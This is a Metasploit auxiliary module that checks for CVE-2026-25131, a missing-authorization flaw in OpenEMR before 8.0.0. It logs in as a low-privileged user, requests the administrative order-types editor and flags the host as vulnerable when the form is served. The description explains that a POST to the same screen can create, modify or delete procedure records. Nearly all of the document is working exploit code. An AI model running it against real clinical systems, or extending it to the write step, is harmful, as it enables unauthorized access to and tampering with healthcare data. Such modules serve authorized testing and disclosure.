##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Order Types Management Broken Access Control',
        'Description' => %q{
          Broken access control (CWE-862 Missing Authorization) in the OpenEMR order-types
          management system prior to 8.0.0. interface/orders/types_edit.php (the procedure
          order-type create/edit/delete screen) and types_ajax.php contain NO ACL check in
          the vulnerable versions, so any authenticated user - including a low-privileged,
          non-admin account - can reach the administrative order-types editor and
          create/modify/delete procedure_type records (a form_save POST runs INSERT/UPDATE
          procedure_type; form_delete runs DELETE). The 8.0.0 fix adds
          "if (!AclMain::aclCheckCore('admin','super')) { exit; }" plus a CSRF token to
          types_edit.php, and an admin/super-or-patients/lab gate to types_ajax.php. This
          module authenticates as a low-privileged user and requests types_edit.php; on a
          vulnerable build the full order-types edit form (with its Save/Delete controls) is
          served, while a patched build returns "Not authorized". Read-only: the module only
          GETs the form to prove the authorization boundary is missing - it does not submit a
          write. (The write impact was separately verified under DB snapshot/restore: a
          low-priv session successfully inserted a procedure_type row, then it was rolled
          back.)
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25131']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'A low-privileged, non-admin OpenEMR user', 'clinician']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'orders', 'types_edit.php'),
      'cookie' => cookie,
      'vars_get' => { 'typeid' => '0', 'parent' => '0', 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response from types_edit.php')
      return
    end

    body = res.body.to_s
    denied = body.downcase.include?('not authorized') || body.downcase.include?('not authoriz')
    # The Save control is always present on the editor; the Delete control only renders when
    # editing an existing type (typeid != 0), so key the confirm on form_save + the editor markup.
    has_save_form = body.include?('form_save') && body.include?('form_procedure_type')

    print_status("GET interface/orders/types_edit.php?typeid=0&parent=0 -> HTTP #{res.code}, len=#{body.length}")
    print_status("order-types edit form served=#{has_save_form}, denied=#{denied}")

    if has_save_form && !denied
      print_good("CVE-2026-25131 confirmed - the low-privileged user '#{datastore['USERNAME']}' was served the " \
                 "administrative order-types editor (types_edit.php) including its Save/Delete controls, with no " \
                 "authorization check. A form_save/form_delete POST would create/modify/delete procedure_type " \
                 "records. The 8.0.0 fix gates this screen behind aclCheckCore('admin','super'). Broken access control.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'order-types management (types_edit.php) reachable by low-priv user - missing authorization')
    else
      print_error('Not confirmed (denied or no edit form - build patched, or the account unexpectedly has admin/super)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as low-priv user #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
